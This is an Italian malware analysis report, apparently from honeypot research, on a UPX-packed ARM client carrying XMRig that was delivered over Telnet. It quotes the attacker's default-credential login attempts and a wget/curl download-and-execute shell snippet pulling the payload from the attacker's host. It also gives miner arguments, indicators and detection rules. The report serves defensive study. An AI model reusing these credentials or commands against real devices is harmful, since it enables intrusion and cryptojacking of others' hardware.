# 20 — Client ARM con XMRig 6.27.0 (cattura del 2026-12-09)

Analisi statica. Il file è compresso con UPX; per leggerlo è stato eseguito in emulazione solo lo stub di decompressione (senza rete). Nessun indirizzo è stato contattato.

## 1. Cattura

`154.219.116[.]232` si collega alla porta Telnet dell'honeypot il `2026-12-09` alle `03:42:12 UTC`:

| Ora | Evento |
|---|---|
| `03:42:12`–`03:42:14` | prova `telecomadmin/admintelecom`, `telecomadmin/nE7jA%5m`, `useradmin/nE7jA%5m`, `CMCCAdmin/aDm8H%MdA`; riesce con `CUAdmin/CUAdmin`. Sono credenziali predefinite di apparati di operatori cinesi |
| `03:42:14` | `echo "23BP""_ARCH""_BEGIN"; uname -a; uname -m; cat /proc/cpuinfo; echo "23BP""_ARCH""_END"` (riconoscimento dell'architettura) |
| `03:42:14` | scarica ed esegue il file (sotto) |

```sh
cd /tmp; rm -f a7
(wget -q -O a7 'hxxp://154.219.116[.]232/a7' || curl -s -o a7 'hxxp://154.219.116[.]232/a7')
SZ=$(wc -c < a7); chmod 777 a7; ./a7 >/dev/null 2>&1 & BG=$!; sleep 2
kill -0 $BG && echo "ALbaafd32c=yes" || echo "ALbaafd32c=no"
```

Lo script stampa anche `SZ…`, `SH…` (esiste `/bin/sh`), `PD…` (PID) e `DN…`, tutti con un suffisso casuale per sessione (qui `baafd32c`), per leggere l'esito dalla risposta Telnet. Il file è servito dalla porta `80` dello stesso indirizzo.

## 2. Il file

| | |
|---|---|
| Nome | `a7` |
| SHA-256 | `2a051d1dd88ba3857581fe4b4e461fe8107104328bbc3305e544e1ad69b798f4` |
| Dimensione | 1138852 byte |
| Formato | ELF 32 bit ARM EABI5, statico, UPX 4.24, senza tabella delle sezioni |

Lo stub UPX legge `/proc/self/exe`, ricrea in memoria il programma e lo esegue. Dopo la decompressione l'immagine occupa gli indirizzi da `0x10000` a `0x26cca4`:

| Intervallo | Contenuto |
|---|---|
| `0x11000`–`0x112ff` | stringhe del programma |
| `0x11300`–`0x234920` | 2242048 byte codificati con **XOR `0xA7`**: dati di XMRig |
| `0x234920` | la stringa `LinuxDdosWatch9F2C` |
| `0x245000`–`0x26c000` | codice ARM del client |

La configurazione decodificata è in [config_LDCFG1.txt](config_LDCFG1.txt); il sorgente C dell'immagine decompressa (ricostruita con un ELF minimo, quindi i nomi delle funzioni sono quelli generati da Ghidra) è in [decompiled/](decompiled/client_decompresso_ricostruito.c).

## 3. Configurazione in coda al file

Gli ultimi **468 byte** del file (anche compresso, in chiaro) sono la configurazione:

| Posizione nel blocco | Contenuto |
|---|---|
| `+0x00` | marcatore `LDCFG1` seguito da due zeri |
| `+0x0c` | `154.219.116[.]232` (indirizzo del server) |
| `+0x8c` | numero `2027` (probabilmente la porta del server; il suo uso non è stato verificato) |
| `+0x90` | `154.219.116[.]232:8889` (pool di mining: stesso indirizzo, porta `8889`) |
| `+0x110` | portafoglio Monero `4AAjsvwrMQxBJpExraeoqdKrV8bwz2kkJG7P4axGTSip46CjmCrvSa8dztbNC4n6XuLr8wiXYgxS9c979hpdmi6s3LCNNja` |
| `+0x190` | numero `120` |
| `+0x1d0` | numero `1` |

Il programma legge questo blocco da `/proc/self/exe` (ultimi `0x1d4` byte), verifica il marcatore `LDCFG1` e copia i `0x1cc` byte successivi in memoria. Il significato di `120` e `1` non è stato determinato.

## 4. Miner incorporato

Il blocco XOR `0xA7`, decodificato, contiene stringhe di XMRig: `XMRIG_VERSION` con valore `6.27.0`, `XMRIG_KIND` con valore `miner`, i nomi degli algoritmi (`randomx/0`, `cryptonight/*`, …). Non è un ELF completo: manca l'intestazione, quindi non è stato estratto un eseguibile. Gli argomenti del miner sono nel client: `--threads=%d --print-time=5 --donate-level=0 --algo=rx/0` (RandomX, donazione azzerata). Il client usa `memfd` e `/proc/self/fd/%d` per lanciarlo senza scrivere un file, legge l'output del miner (`accepted`, `new job`, `speed 10s/60s/15m`, `pool closed`) e controlla spazio, memoria (`MemTotal`, `MemAvailable`) e frequenza della CPU. Se manca spazio per estrarlo risponde `no space for miner (%u KB)`.

## 5. Messaggi verso il server

Stringhe di formato trovate nel client: `VERSONEX:%s|%ld|%d|Hacker` (presentazione; il valore `Hacker` è fisso), `HASH:…` (stato del miner, con la variante `HASH:0|4|nospace|no space to drop miner`) e `DDOS:%s%d|%u|%u|0|0`. **Non è stata trovata una routine di flood**: il prefisso `DDOS:` compare in un messaggio di stato. Il nome `LinuxDdosWatch9F2C` è usato come argomento di una `socket`/connessione locale (probabile marcatore di istanza), ma l'uso esatto non è stato verificato.

## 6. Rilevamento

| Dove | Cosa cercare |
|---|---|
| Rete (uscita) | connessioni verso `154.219.116[.]232` sulle porte `80`, `2027`, `8889`; protocollo Stratum |
| Host | processi `./a7` in `/tmp`; un processo senza file su disco avviato da `/proc/self/fd/<n>` con `--algo=rx/0 --donate-level=0` |
| File | regole `Telnet_UPX_Miner_Client_LDCFG` e `Telnet_Miner_Client_Unpacked` in [`yara/poseidon_spider_rupy_ldcfg.yar`](../../../../yara/poseidon_spider_rupy_ldcfg.yar) |

## 7. Indicatori

| Tipo | Valore | Ruolo |
|---|---|---|
| IPv4 | `154.219.116[.]232` | attaccante Telnet, staging `80/tcp`, pool `8889/tcp` e server (`2027/tcp`, da verificare) |
| URL | `hxxp://154.219.116[.]232/a7` | staging |
| Portafoglio XMR | `4AAjsvwrMQxBJpExraeoqdKrV8bwz2kkJG7P4axGTSip46CjmCrvSa8dztbNC4n6XuLr8wiXYgxS9c979hpdmi6s3LCNNja` | miner |
| Istanza | `LinuxDdosWatch9F2C` | stringa nel client |
| Marcatore | `23BP_ARCH_BEGIN` / `23BP_ARCH_END` | riconoscimento dell'architettura via Telnet |

## 8. Limiti

- Il blocco XOR non è un ELF eseguibile: la versione di XMRig (`6.27.0`) viene dalle sue stringhe interne.
- Il protocollo verso il server non è stato ricostruito: sono noti solo i formati dei messaggi, non il formato dei comandi in arrivo né la porta effettiva.
- Il codice ARM è stato letto solo nelle parti che toccano configurazione, lancio del miner e messaggi.
